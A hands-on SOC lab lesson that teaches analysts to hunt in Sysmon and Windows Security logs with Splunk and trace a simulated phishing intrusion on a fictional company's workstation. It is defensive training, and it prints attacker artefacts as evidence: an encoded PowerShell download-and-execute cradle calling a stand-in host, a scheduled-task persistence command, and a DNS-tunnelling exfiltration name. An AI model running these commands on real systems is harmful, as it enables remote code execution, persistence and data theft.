# Lesson 02 - Windows telemetry: Sysmon and the Security log

Before you hunt in endpoint data you need to know what it looks like: which event types exist, which
fields matter, what "normal" looks like at Meridian Freight, and how to follow a chain of processes.
On the way you will spot the first real signs of the intrusion.

## What you'll learn

- Which Sysmon and Windows Security event IDs the lab has, and what each one means
- How to build a baseline (who starts the most processes, which hosts are busiest) and spot what stands out
- How to follow a process tree with `ProcessGuid` / `ParentProcessGuid`
- What Sysmon adds compared with the built-in Security event 4688
- How to decode encoded PowerShell, and why "encoded" alone does not mean "malicious"
- How logon types, Run keys and DNS volume reveal suspicious activity

## Tools

- Splunk Search & Reporting, http://localhost:8000 (`admin` / `SocLab!2026`), time picker **All time**
- Lab macros `` `sysmon` ``, `` `winsec` ``, `` `winsys` `` (explained in step 1)
- PowerShell for decoding base64
- Reference: [Sysmon event IDs](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#events) ·
  [Windows security auditing](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/security-auditing-overview) ·
  [Logon types](https://learn.microsoft.com/en-us/windows-server/identity/securing-privileged-access/reference-tools-logon-types) ·
  the lab's [Windows / Sysmon cheat sheet](../docs/cheatsheets/windows-sysmon-events.md)

## Time

60-90 minutes

## Before you start

1. In PowerShell, go to the lab folder and start the lesson:

   ```powershell
   cd C:\Users\omara\soc-lab
   .\lab lesson start 02
   ```

   It starts only the services this lesson needs (Splunk) and stops the others, prepares the lesson's
   data, and prints **Ready** with the URLs. Wait for **Ready**.

2. Check: `.\lab status` (in the same PowerShell window) should list `soclab-splunk` as `Up ... (healthy)`.

3. Open http://localhost:8000, log in, click **Apps → Search & Reporting**, and set the time picker
   (right of the search bar) to **All time**. Every search in this lesson is pasted into that search
   bar. The scenario day is yesterday: a narrower time range can hide events.

## New words

| Word | Meaning |
|---|---|
| **Telemetry** | The stream of events a computer records about itself. |
| **Sysmon** | Microsoft's free System Monitor. It logs processes, network connections, files, registry and DNS, with hashes and process IDs. |
| **Event ID** | The number that says what kind of event it is (Sysmon 1 = process created, Security 4624 = successful logon). |
| **Process** | A running program. Its **parent** is the process that started it. |
| **Image** | Sysmon's word for the full path of the program (`C:\Windows\System32\cmd.exe`). |
| **Command line** | The program plus the arguments it was started with. |
| **GUID** | A globally unique ID such as `{22FE2E16-14FF-E24D-8A21-C8E9801A8C0D}`. Never reused, unlike process IDs. |
| **Macro** (Splunk) | Saved SPL you insert with backticks, e.g. `` `sysmon` ``. |
| **Baseline** | What normal looks like, so that abnormal stands out. |
| **Integrity level** | How much Windows trusts a process: Low, Medium (normal user), High (admin), System. |
| **Base64** | A way to write any bytes as plain letters and digits. Not encryption: anyone can decode it. |

Two sources cover the Windows hosts:

- **Sysmon** (`index=sysmon`, sourcetype `sysmon:json`): rich process, network, file, registry and DNS
  events, with hashes and process GUIDs.
- **Windows event logs** (`index=wineventlog`): the built-in **Security** log (logons, 4688 process
  creation, account changes), the **System** log (7045 service installs) and **Defender**'s log.

The lab keeps the native field names (`Image`, `CommandLine`, `ParentImage`, `TargetUserName`...), the
same names Sigma rules use. `EventCode` is an alias of `EventID`: both work.

---

### Step 1 - Inventory the Sysmon events

**The idea.** Before hunting, list what event types you have and how many of each. Rare event types are
interesting by themselves: if something happens once in a whole day, it is worth reading.

**What we're going to do.** Count Sysmon events per event ID.

**Do it.** In Splunk (Search & Reporting, **All time**):

```spl
index=sysmon | stats count by EventID | sort EventID
```
<!-- expect: 582; 946; 939 -->

**What you should see.**

```text
EventID  count
-------  -----
1        582
3        946
10       1
11       293
12       1
13       102
22       939
```

**What just happened.** Seven Sysmon event types:

| ID | Name | Count | Used to find |
|---|---|---|---|
| 1 | Process create | 582 | execution chains, encoded PowerShell |
| 3 | Network connection | 946 | C2, lateral movement, beacons |
| 10 | Process access | **1** | credential theft (one process reading another's memory) |
| 11 | File create | 293 | dropped payloads, dumps, archives |
| 12 | Registry key create/delete | **1** | clean-up of registry tricks |
| 13 | Registry value set | 102 | Run keys, hijacks |
| 22 | DNS query | 939 | C2 domains, DNS tunnelling |

There is exactly **one** process-access event (10) and **one** registry delete (12) in the whole day.
In a real network Sysmon 10 is very noisy; here the Sysmon config keeps only access to `lsass.exe` (the
process that holds Windows passwords), which is why a single event is worth reading. Lesson 03 does.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `index=sysmon` | All Sysmon events. |
| `\| stats count by EventID` | One row per event ID with the number of events. |
| `\| sort EventID` | Order by event ID, smallest first. |

**How this leads to the next step.** Sysmon is one source. Windows' own logs record things Sysmon
doesn't, such as logons and account changes. Inventory those next.

---

### Step 2 - Inventory the Windows logs

**The idea.** The `wineventlog` index mixes three logs (Security, System, Defender). The `source` field
says which log an event came from. Knowing the important IDs by heart speeds up every investigation.

**What we're going to do.** Count events per log and event ID.

**Do it.** In Splunk (**All time**):

```spl
index=wineventlog | stats count by source EventID | sort source EventID
```
<!-- expect: 4624; 4688; 7045; 5001; 1102 -->

**What you should see.**

```text
source                                                      EventID  count
WinEventLog:Microsoft-Windows-Windows Defender/Operational  5001     1
WinEventLog:Microsoft-Windows-Windows Defender/Operational  5007     1
WinEventLog:Security                                        1102     1
WinEventLog:Security                                        4624     152
WinEventLog:Security                                        4625     6
WinEventLog:Security                                        4648     1
WinEventLog:Security                                        4672     4
WinEventLog:Security                                        4688     582
WinEventLog:Security                                        4698     1
WinEventLog:Security                                        4720     1
WinEventLog:Security                                        4728     1
WinEventLog:Security                                        5140     48
WinEventLog:System                                          7045     2
```

**What just happened.** What each ID means:

| ID | Log | Meaning |
|---|---|---|
| 4624 | Security | Successful logon (look at `LogonType`, `IpAddress`, `WorkstationName`) |
| 4625 | Security | Failed logon (`Status`/`SubStatus` say why; `0xc000006a` = wrong password) |
| 4648 | Security | Logon with explicit credentials (`runas`, PsExec `-u -p`) |
| 4672 | Security | Special privileges assigned: an admin-equivalent logon |
| 4688 | Security | Process created (the built-in alternative to Sysmon 1) |
| 4698 | Security | Scheduled task created |
| 4720 | Security | User account created |
| 4728 | Security | Member added to a global security group (e.g. Domain Admins) |
| 1102 | Security | The Security log was cleared |
| 5140 | Security | Network share accessed (`\\*\ADMIN$` = remote administration) |
| 7045 | System | New service installed |
| 5001 / 5007 | Defender | Real-time protection disabled / Defender settings changed |

4688 (582) has exactly as many events as Sysmon 1 (582): two views of the same process starts. Several
IDs appear only once or twice (1102, 4698, 4720, 4728, 5001, 5007, 7045). On a normal day, a cleared
Security log or a disabled Defender should never happen.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `index=wineventlog` | Security, System and Defender events. |
| `\| stats count by source EventID` | One row per (log, event ID) pair. |
| `\| sort source EventID` | Sort by log, then by ID. |

The lab has macros for the two main logs: `` `winsec` `` = `index=wineventlog source="WinEventLog:Security"`
and `` `winsys` `` = `index=wineventlog source="WinEventLog:System"`. Likewise `` `sysmon` `` =
`index=sysmon sourcetype="sysmon:json"`. Type them with backticks; the rest of the lesson uses them.

**How this leads to the next step.** You know *what* is logged. Next: *who* is normally busy, so that
unusual activity stands out.

---

### Step 3 - Baseline the hosts and the accounts

**The idea.** A baseline answers "what is normal here?". Without one, every PowerShell run looks
suspicious, or none does. Start simple: which host and which account start the most processes?

**What we're going to do.** Count process starts per host, then per user.

**Do it.** In Splunk (**All time**), run each search separately:

```spl
index=sysmon EventID=1 | stats count by Computer | sort - count
```
<!-- expect: WS-FIN-07.meridian.local; 106 -->

```spl
index=sysmon EventID=1 | stats count dc(Image) AS distinct_images by User | sort - count
```
<!-- expect: NT AUTHORITY; SYSTEM; 333 -->

**What you should see.**

```text
Computer                    count
WS-FIN-07.meridian.local    106
WS-IT-01.meridian.local     93
WS-SALES-11.meridian.local  85
...
DC01.meridian.local         30

User                  count  distinct_images
NT AUTHORITY\SYSTEM   333    12
MERIDIAN\j.harlow     61     22
MERIDIAN\m.reyes      46     18
MERIDIAN\a.okafor     38     10
MERIDIAN\d.whitfield  38     10
MERIDIAN\t.brennan    35     10
MERIDIAN\p.nakamura   31     10
```

**What just happened.** **WS-FIN-07** starts the most processes (106). **`NT AUTHORITY\SYSTEM`** starts
the most overall (333): it is not a person but Windows itself - services, scheduled tasks and the SCCM
agent all run as SYSTEM. That is why "who ran it" alone is a weak signal; always look at the parent.

Look at `distinct_images` too: most users run about 10 different programs, but **j.harlow runs 22**,
more even than the IT admin m.reyes (18). j.harlow owns WS-FIN-07. Two observations, one person.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `stats count by Computer` | Process starts per host. |
| `sort - count` | Highest first. |
| `dc(Image)` | "Distinct count": how many *different* programs. |
| `AS distinct_images` | Name the new column. |
| `by User` | One row per account. |

**How this leads to the next step.** Where do j.harlow's extra programs come from? A classic place to
look is what Office applications start, because phishing documents run their code through Office.

---

### Step 4 - Office children: what do Excel, Word and Outlook start?

**The idea.** Office programs normally start very few other programs. A spreadsheet starting a command
shell is a textbook sign of a malicious macro. The lab's Splunk app creates two handy fields from the
paths: `process_name` (from `Image`) and `parent_process_name` (from `ParentImage`), e.g. `cmd.exe`.

**What we're going to do.** List every process started by EXCEL.EXE, WINWORD.EXE or OUTLOOK.EXE, then
look at the odd one out.

**Do it.** In Splunk (**All time**):

```spl
`sysmon` EventID=1 parent_process_name IN ("EXCEL.EXE", "WINWORD.EXE", "OUTLOOK.EXE")
| stats count by parent_process_name process_name
```
<!-- expect: splwow64.exe; cmd.exe -->

Then the details of the strange one:

```spl
`sysmon` EventID=1 ParentImage="*\\EXCEL.EXE" Image="*\\cmd.exe"
| table _time Computer User IntegrityLevel CommandLine
```
<!-- expect: WS-FIN-07.meridian.local; j.harlow -->

**What you should see.**

```text
parent_process_name  process_name  count
EXCEL.EXE            cmd.exe       1
EXCEL.EXE            splwow64.exe  19
OUTLOOK.EXE          EXCEL.EXE     1
WINWORD.EXE          splwow64.exe  16

_time                          Computer                  User               IntegrityLevel  CommandLine
2026-12-09T09:31:40.000+00:00  WS-FIN-07.meridian.local  MERIDIAN\j.harlow  Medium          C:\Windows\System32\cmd.exe /c powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3...
```

**What just happened.** The normal child is `splwow64.exe`, the 64-bit print driver host: people print
documents. The child that does not belong is **cmd.exe**, started by EXCEL.EXE on **WS-FIN-07** at
**09:31:40 UTC** as **MERIDIAN\j.harlow** (Medium integrity = a normal user). Its command line runs a
hidden PowerShell with an encoded command (`-enc`). Also note `OUTLOOK.EXE` started `EXCEL.EXE` once:
someone opened a spreadsheet straight from an email.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `` `sysmon` `` | The macro: `index=sysmon sourcetype="sysmon:json"`. |
| `parent_process_name IN ("A", "B", "C")` | The parent's file name is any of the three. |
| `stats count by parent_process_name process_name` | One row per parent/child pair. |
| `ParentImage="*\\EXCEL.EXE"` | The parent's full path ends in `\EXCEL.EXE` (`\\` = one escaped backslash). |
| `\| table _time Computer User IntegrityLevel CommandLine` | Show those fields as columns, one row per event. |

**How this leads to the next step.** That cmd.exe started *something*. To see what, you follow the
process tree downwards.

---

### Step 5 - Follow the tree with GUIDs: the child

**The idea.** Every Sysmon process event carries the process's own `ProcessGuid` and its parent's
`ParentProcessGuid`. Process IDs (numbers like 10108) are reused by Windows; GUIDs never are. So "find
the children of X" means "find events whose `ParentProcessGuid` equals X's `ProcessGuid`".

**What we're going to do.** Get the cmd.exe's GUID, search for its children by hand, then let Splunk
do the copy-paste with a subsearch.

**Do it.** In Splunk (**All time**), first get the GUID:

```spl
`sysmon` EventID=1 ParentImage="*\\EXCEL.EXE" Image="*\\cmd.exe"
| table _time Computer User ProcessGuid ParentProcessGuid
```
<!-- expect: 22FE2E16-14FF-E24D-8A21-C8E9801A8C0D -->

Copy the `ProcessGuid` value and search for it as a parent:

```spl
`sysmon` EventID=1 ParentProcessGuid="{22FE2E16-14FF-E24D-8A21-C8E9801A8C0D}"
| table _time Image CommandLine ProcessGuid
```
<!-- expect: powershell.exe; 3BD60CC9-87A6-C6D7-6A80-0B43F6C60FE5 -->

The same thing in one search, with a **subsearch** in square brackets:

```spl
`sysmon` EventID=1
    [ search `sysmon` EventID=1 ParentImage="*\\EXCEL.EXE" Image="*\\cmd.exe"
      | fields ProcessGuid | rename ProcessGuid AS ParentProcessGuid ]
| table _time Image CommandLine
```
<!-- expect: powershell.exe -->

**What you should see.**

```text
_time                          Computer                  User               ProcessGuid                             ParentProcessGuid
2026-12-09T09:31:40.000+00:00  WS-FIN-07.meridian.local  MERIDIAN\j.harlow  {22FE2E16-14FF-E24D-8A21-C8E9801A8C0D}  {7D7724CA-5303-CD5C-DDA5-6D1113F1BB2D}

_time                          Image                                                      CommandLine                                   ProcessGuid
2026-12-09T09:31:40.600+00:00  C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe  powershell  -nop -w hidden -enc SQBFAFgA...  {3BD60CC9-87A6-C6D7-6A80-0B43F6C60FE5}
```

The subsearch version returns the same powershell.exe row.

**What just happened.** cmd.exe's only child is **powershell.exe**, 0.6 seconds later, with the encoded
command. How the subsearch works: Splunk runs the part in `[ ... ]` first. It returns one field,
renamed to `ParentProcessGuid`, and Splunk pastes it into the outer search as
`( ( ParentProcessGuid="{22FE2E16-14FF-E24D-8A21-C8E9801A8C0D}" ) )` - exactly what you typed by hand.
(Add `| format` to the end of the inner search, run it alone, and you see that text.)

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `ParentProcessGuid="{...}"` | Events whose parent is that exact process. Quotes because of the braces. |
| `[ search ... ]` | A subsearch: runs first, its result becomes a filter for the outer search. |
| `\| fields ProcessGuid` | Keep only that field from the inner result. |
| `\| rename ProcessGuid AS ParentProcessGuid` | Rename it, so the outer search matches it against the *parent* field. |
| `\| table _time Image CommandLine` | Show the children. |

**How this leads to the next step.** PowerShell is the second level. What did *it* start? Same trick,
one level deeper.

---

### Step 6 - Follow the tree: the grandchildren

**The idea.** Repeat the GUID trick on the PowerShell process. Nesting a subsearch inside a subsearch
walks two levels down in one search.

**What we're going to do.** Find PowerShell's children, by hand and with a nested subsearch, and write
the whole chain.

**Do it.** In Splunk (**All time**), by hand with PowerShell's GUID from step 5:

```spl
`sysmon` EventID=1 ParentProcessGuid="{3BD60CC9-87A6-C6D7-6A80-0B43F6C60FE5}"
| table _time Image CommandLine
```
<!-- expect: schtasks.exe; msteamsupd.exe -->

Or with nested subsearches (innermost runs first):

```spl
`sysmon` EventID=1
    [ search `sysmon` EventID=1
        [ search `sysmon` EventID=1 ParentImage="*\\EXCEL.EXE" Image="*\\cmd.exe"
          | fields ProcessGuid | rename ProcessGuid AS ParentProcessGuid ]
      | fields ProcessGuid | rename ProcessGuid AS ParentProcessGuid ]
| table _time Image CommandLine
```
<!-- expect: schtasks.exe; msteamsupd.exe -->

**What you should see.**

```text
_time                          Image                                                                    CommandLine
2026-12-09T09:32:03.000+00:00  C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe  "C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe"
2026-12-09T09:31:55.000+00:00  C:\Windows\System32\schtasks.exe                                         "C:\Windows\system32\schtasks.exe" /create /tn "\Microsoft\Windows\OneDriveSync Health" /tr C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe /sc onlogon /rl limited /f
```

**What just happened.** PowerShell started two programs:

- `schtasks.exe /create` - a **scheduled task** named `\Microsoft\Windows\OneDriveSync Health` that runs
  `msteamsupd.exe` at every logon (`/sc onlogon`). A way to survive reboots.
- `msteamsupd.exe` from `C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\` - an unknown program
  in the user's own profile folder, posing as a Teams updater.

Going *up* the tree works the same way (search the parent's GUID in `ProcessGuid`): EXCEL.EXE's parent
was OUTLOOK.EXE. The full chain:

```text
OUTLOOK.EXE > EXCEL.EXE > cmd.exe > powershell.exe > schtasks.exe
                                                   > msteamsupd.exe
```

Lesson 03 picks the story up from here.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| innermost `[ search ... ]` | Finds the cmd.exe and returns its GUID as `ParentProcessGuid`. |
| middle `[ search ... ]` | Finds cmd.exe's children (powershell.exe) and returns *their* GUIDs as `ParentProcessGuid`. |
| outer search | Finds powershell.exe's children. |
| `/sc onlogon` (in the schtasks command line) | Task trigger: run at every logon. |

**How this leads to the next step.** The PowerShell process is the pivot of the whole chain. Windows
logged it twice: in Sysmon (event 1) and in the Security log (event 4688). Compare what each one tells you.

---

### Step 7 - Sysmon 1 vs Security 4688

**The idea.** Many companies only have the built-in Security log, not Sysmon. Knowing what 4688 lacks
tells you what you lose without Sysmon, and how to read 4688's coded fields when it's all you have.

**What we're going to do.** Show the same PowerShell process from both sources side by side.

**Do it.** In Splunk (**All time**), run each search:

```spl
`sysmon` EventID=1 Computer="WS-FIN-07*" Image="*\\powershell.exe" ParentImage="*\\cmd.exe"
| table _time User IntegrityLevel Hashes ParentCommandLine CurrentDirectory
```
<!-- expect: j.harlow; Medium; SHA256= -->

```spl
`winsec` EventID=4688 Computer="WS-FIN-07*" NewProcessName="*\\powershell.exe" ParentProcessName="*\\cmd.exe"
| table _time SubjectUserName NewProcessName ParentProcessName TokenElevationType MandatoryLabel
```
<!-- expect: j.harlow; %%1938; S-1-16-8192 -->

**What you should see.**

```text
_time                          User               IntegrityLevel  Hashes                                                       ParentCommandLine                          CurrentDirectory
2026-12-09T09:31:40.600+00:00  MERIDIAN\j.harlow  Medium          MD5=D936B6923ADEF5DF8B1C8147066961A4,SHA256=AA150E50EAA8...  C:\Windows\System32\cmd.exe /c powershell  C:\Windows\system32\
                                                                                                                                  -nop -w hidden -enc SQBFAFgA...

_time                          SubjectUserName  NewProcessName                                             ParentProcessName            TokenElevationType  MandatoryLabel
2026-12-09T09:31:40.600+00:00  j.harlow         C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe  C:\Windows\System32\cmd.exe  %%1938              S-1-16-8192
```

**What just happened.** Same process, same time, two views.

Sysmon adds: **hashes** (MD5, SHA256, IMPHASH - to look the file up in threat intel), the **parent's
command line** (4688 only has the parent's path), the current directory, the process **GUIDs**, and the
file's own metadata (`OriginalFileName` `PowerShell.EXE`, `Company` `Microsoft Corporation`, `Description`
`Windows PowerShell`).

4688 writes elevation as codes:

| Field | Value | Meaning |
|---|---|---|
| `TokenElevationType` | `%%1936` | Full token (SYSTEM, or UAC off) |
| | `%%1937` | Elevated (run as administrator) |
| | **`%%1938`** | **Limited** - a normal user token |
| `MandatoryLabel` | **`S-1-16-8192`** | **Medium** integrity |
| | `S-1-16-12288` | High |
| | `S-1-16-16384` | System |

So both agree: PowerShell ran as j.harlow, not elevated, Medium integrity. (Remember that: in lesson 03
the attacker climbs to High.)

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `Computer="WS-FIN-07*"` | Host name starts with `WS-FIN-07` (the `*` covers `.meridian.local`). |
| `Hashes` | Sysmon field: `MD5=...,SHA256=...,IMPHASH=...` in one string. |
| `` `winsec` EventID=4688 `` | Security-log process creation. |
| `NewProcessName` / `ParentProcessName` | 4688's names for Sysmon's `Image` / `ParentImage`. |
| `SubjectUserName` | The account that started the process (no domain prefix in 4688). |

**How this leads to the next step.** Both views show `-enc` and a long string. "Encoded PowerShell"
sounds bad - but the briefing said SCCM also runs PowerShell every hour. Count all encoded runs first.

---

### Step 8 - Encoded PowerShell: count who does it

**The idea.** `powershell -enc <base64>` runs a script written in base64. Attackers use it to hide what
they run, but management tools use it too, to avoid quoting problems. Grouping by parent and user
separates the two.

**What we're going to do.** Count every PowerShell run with `-enc` or `-EncodedCommand`, per parent and user.

**Do it.** In Splunk (**All time**):

```spl
`sysmon` EventID=1 Image="*\\powershell.exe" (CommandLine="* -enc *" OR CommandLine="* -EncodedCommand *")
| stats count dc(Computer) AS hosts by ParentImage User
```
<!-- expect: CcmExec.exe; 144; cmd.exe; j.harlow -->

**What you should see.**

```text
ParentImage                  User                 count  hosts
C:\Windows\CCM\CcmExec.exe   NT AUTHORITY\SYSTEM  144    6
C:\Windows\System32\cmd.exe  MERIDIAN\j.harlow    1      1
```

**What just happened.** Two groups:

- **144 runs** by `C:\Windows\CCM\CcmExec.exe` (the ConfigMgr/SCCM client) as SYSTEM, on **6 hosts**:
  once an hour on each of the six workstations (6 x 24 = 144). This is the health check the briefing
  mentioned.
- **1 run** by `cmd.exe` as j.harlow on 1 host: the one from steps 4-6.

A rule that alerts on "encoded PowerShell" would fire 145 times a day here; lesson 01 showed what the
tests think of that.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `Image="*\\powershell.exe"` | The new process is PowerShell. |
| `( A OR B )` | Either command-line pattern. The parentheses keep the `OR` together (lesson 03 explains why that matters). |
| `CommandLine="* -enc *"` | Contains ` -enc ` with a space on both sides. |
| `dc(Computer) AS hosts` | On how many different hosts. |
| `by ParentImage User` | One row per parent program and account. |

**How this leads to the next step.** Counts don't tell you what the scripts *do*. Decode one command
from each group.

---

### Step 9 - Decode the encoded commands

**The idea.** The `-enc` value is base64 of the script text in **UTF-16LE** (two bytes per character,
the way Windows stores text). Decode it as UTF-16LE and you get readable PowerShell. Decode it as UTF-8 by
mistake and you get letters separated by dots.

**What we're going to do.** Decode the attacker's command and one SCCM command in PowerShell.

**Do it.** In PowerShell (any folder). The first string is the `-enc` value from step 4; the second is
from one SCCM run (`CommandLine` of any event with `ParentImage="*\\CCM\\CcmExec.exe"`):

```powershell
$b64 = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZgBpAGwAZQBzAC4AZAByAG8AcAB6AG8AbgBlAC0AcwBoAGEAcgBlAC4AdABlAHMAdAAvAGEALgBwAHMAMQAnACkA'
[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b64))

$sccm = 'RwBlAHQALQBDAGkAbQBJAG4AcwB0AGEAbgBjAGUAIABXAGkAbgAzADIAXwBPAHAAZQByAGEAdABpAG4AZwBTAHkAcwB0AGUAbQAgAHwAIABTAGUAbABlAGMAdAAtAE8AYgBqAGUAYwB0ACAATABhAHMAdABCAG8AbwB0AFUAcABUAGkAbQBlACwAIABGAHIAZQBlAFAAaAB5AHMAaQBjAGEAbABNAGUAbQBvAHIAeQAgAHwAIABDAG8AbgB2AGUAcgB0AFQAbwAtAEoAcwBvAG4A'
[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($sccm))
```

**What you should see.**

```text
IEX (New-Object Net.WebClient).DownloadString('http://files.dropzone-share.test/a.ps1')
Get-CimInstance Win32_OperatingSystem | Select-Object LastBootUpTime, FreePhysicalMemory | ConvertTo-Json
```

**What just happened.**

- **j.harlow's run**: download a script from `http://files.dropzone-share.test/a.ps1` and execute it in
  memory (`IEX` = Invoke-Expression). Nothing is written to disk first. **Malicious.**
- **SCCM's run**: read the last boot time and free memory and print them as JSON. A health check.
  **Benign.**

The lesson: "encoded PowerShell" alone is not malicious here; **who** runs it and **what it decodes to**
decide. Lesson 09 tunes the Sigma rule exactly this way.

In CyberChef (https://gchq.github.io/CyberChef/) the same recipe is **From Base64** then **Decode text:
UTF-16LE (1200)**. If you decode as UTF-8 instead you get `I.E.X. .(.N.e.w.-.O.` - the dots are the zero
bytes of UTF-16.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `$b64 = '...'` | Store the base64 text in a variable. Single quotes: PowerShell takes it literally. |
| `[Convert]::FromBase64String($b64)` | Base64 text → raw bytes. |
| `[Text.Encoding]::Unicode` | .NET's name for UTF-16LE. |
| `.GetString(...)` | Bytes → readable text, using that encoding. |

**How this leads to the next step.** Malicious code ran as j.harlow on WS-FIN-07 at 09:31. Who else
had logged on to that machine that day? Logons can matter as much as processes.

---

### Step 10 - Logon types

**The idea.** Event 4624 has a `LogonType`: **2** interactive (at the keyboard), **3** network (file
shares, domain controller checks), **7** unlock, **10** RemoteInteractive (RDP), **11** cached. A rare
logon type on a workstation deserves a look.

**What we're going to do.** Count successful logons per type, then look at the rarest one.

**Do it.** In Splunk (**All time**):

```spl
`winsec` EventID=4624 | stats count by LogonType
```
<!-- expect: 139 -->

```spl
`winsec` EventID=4624 LogonType=10 | table _time Computer TargetUserName IpAddress WorkstationName
```
<!-- expect: m.reyes; WS-FIN-07.meridian.local; 10.10.20.11 -->

**What you should see.**

```text
LogonType  count
10         1
2          6
3          139
7          6

_time                          Computer                  TargetUserName  IpAddress    WorkstationName
2026-12-09T08:47:05.000+00:00  WS-FIN-07.meridian.local  m.reyes         10.10.20.11  WS-IT-01
```

**What just happened.** Type 3 (network) dominates with 139: file shares and Kerberos logons to the
domain controller. Then 2 (interactive) and 7 (unlock). **Type 10 (RDP) appears once**: at **08:47:05
UTC** the IT admin **m.reyes** connected by Remote Desktop from WS-IT-01 (10.10.20.11) into
**WS-FIN-07**. A 4672 (special privileges) event goes with it: m.reyes is a domain admin.

Why it matters: when a domain admin logs on interactively to a workstation, their credentials stay in
that machine's LSASS memory. WS-FIN-07 was compromised 45 minutes later, the same day. If the attacker
reads LSASS, they get a domain admin's credentials. Keep this in mind for lesson 03.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `` `winsec` EventID=4624 `` | Successful logons from the Security log. |
| `stats count by LogonType` | How many of each type. |
| `LogonType=10` | Only RDP logons. |
| `TargetUserName` | Who logged on. |
| `IpAddress` / `WorkstationName` | Where they came from. |

**How this leads to the next step.** In step 6 the attacker created a scheduled task to survive reboots.
Attackers often use a second, simpler autostart: a registry Run key.

---

### Step 11 - Run keys

**The idea.** Programs listed under `...\CurrentVersion\Run\` in the registry start automatically when
the user logs on. Legitimate software uses it (OneDrive does); so does malware. Sysmon event 13 records
every registry value written.

**What we're going to do.** List every write under a Run key, grouped by the program that wrote it and
the value it wrote.

**Do it.** In Splunk (**All time**):

```spl
`sysmon` EventID=13 TargetObject="*\\CurrentVersion\\Run\\*"
| stats count values(Computer) AS hosts by Image Details
```
<!-- expect: OneDrive.exe; msteamsupd.exe -->

**What you should see.** (Paths shortened.)

```text
Image                                                       Details                                                                 count  hosts
C:\Users\a.okafor\AppData\Local\Microsoft\OneDrive\OneDrive.exe    "C:\Users\a.okafor\...\OneDrive\OneDrive.exe" /background      1      WS-HR-03.meridian.local
C:\Users\d.whitfield\AppData\Local\Microsoft\OneDrive\OneDrive.exe "C:\Users\d.whitfield\...\OneDrive\OneDrive.exe" /background  1      WS-FIN-04.meridian.local
C:\Users\j.harlow\AppData\Local\Microsoft\OneDrive\OneDrive.exe    "C:\Users\j.harlow\...\OneDrive\OneDrive.exe" /background      1      WS-FIN-07.meridian.local
C:\Users\m.reyes\AppData\Local\Microsoft\OneDrive\OneDrive.exe     "C:\Users\m.reyes\...\OneDrive\OneDrive.exe" /background       1      WS-IT-01.meridian.local
C:\Users\p.nakamura\AppData\Local\Microsoft\OneDrive\OneDrive.exe  "C:\Users\p.nakamura\...\OneDrive\OneDrive.exe" /background   1      WS-FIN-02.meridian.local
C:\Users\t.brennan\AppData\Local\Microsoft\OneDrive\OneDrive.exe   "C:\Users\t.brennan\...\OneDrive\OneDrive.exe" /background    1      WS-SALES-11.meridian.local
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe          C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe  1  WS-FIN-07.meridian.local
```

**What just happened.** Six entries are `OneDrive.exe /background`, written by OneDrive itself from
`AppData\Local\Microsoft\OneDrive` on each workstation: normal, one per user. **Escalate the seventh:**
`powershell.exe` wrote a Run value (named `TeamsUpdater`, see `TargetObject`) on WS-FIN-07 at 09:31:52
pointing to `C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe`. In one sentence:
PowerShell writing an autostart entry is unusual, and the real Teams does not live in that folder.

So the implant has **two** ways to restart: the scheduled task (step 6) and this Run key.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `EventID=13` | Sysmon "registry value set". |
| `TargetObject="*\\CurrentVersion\\Run\\*"` | The registry path contains `\CurrentVersion\Run\` (each `\` escaped as `\\`). |
| `Image` | The program that wrote the value. |
| `Details` | The data written: here, the program to autostart. |
| `values(Computer) AS hosts` | The list of distinct hosts for each row. |

**How this leads to the next step.** Processes, logons and registry are covered. The last Sysmon
source is DNS: every name a host looks up. Volume per host is a quick health check.

---

### Step 12 - DNS volume

**The idea.** Normal hosts look up the same few names again and again (their mail server, SharePoint,
Windows Update). A host that asks for a *different* name every time is unusual - especially a server,
which should hardly browse the internet at all.

**What we're going to do.** Count DNS queries and distinct names per host.

**Do it.** In Splunk (**All time**):

```spl
`sysmon` EventID=22 | stats count dc(QueryName) AS distinct_names by Computer | sort - count
```
<!-- expect: SRV-FILE-01.meridian.local; 636 -->

**What you should see.**

```text
Computer                    count  distinct_names
SRV-FILE-01.meridian.local  636    636
WS-FIN-07.meridian.local    186    17
WS-IT-01.meridian.local     29     15
WS-FIN-04.meridian.local    25     14
WS-FIN-02.meridian.local    24     12
WS-HR-03.meridian.local     22     11
WS-SALES-11.meridian.local  17     10
```

**What just happened.** **SRV-FILE-01**, the file server, made **636 DNS queries for 636 different
names**: every name was asked exactly once. Normal hosts repeat a few names: WS-FIN-07 asked 186 times
for only 17 names. (Why so many on WS-FIN-07? 158 of them are for one name; lesson 03 explains.)

Unique names for every query usually means the names themselves carry data - **DNS tunnelling**, a way
to smuggle data out through DNS. The names look like
`fmeknlq6s4er6chffrqbsiwl6fyaidpxkmvejl7rekzv55fn.635.t.exfil-dns.test`. Lessons 03 and 05 dig into it.

**The command, piece by piece.**

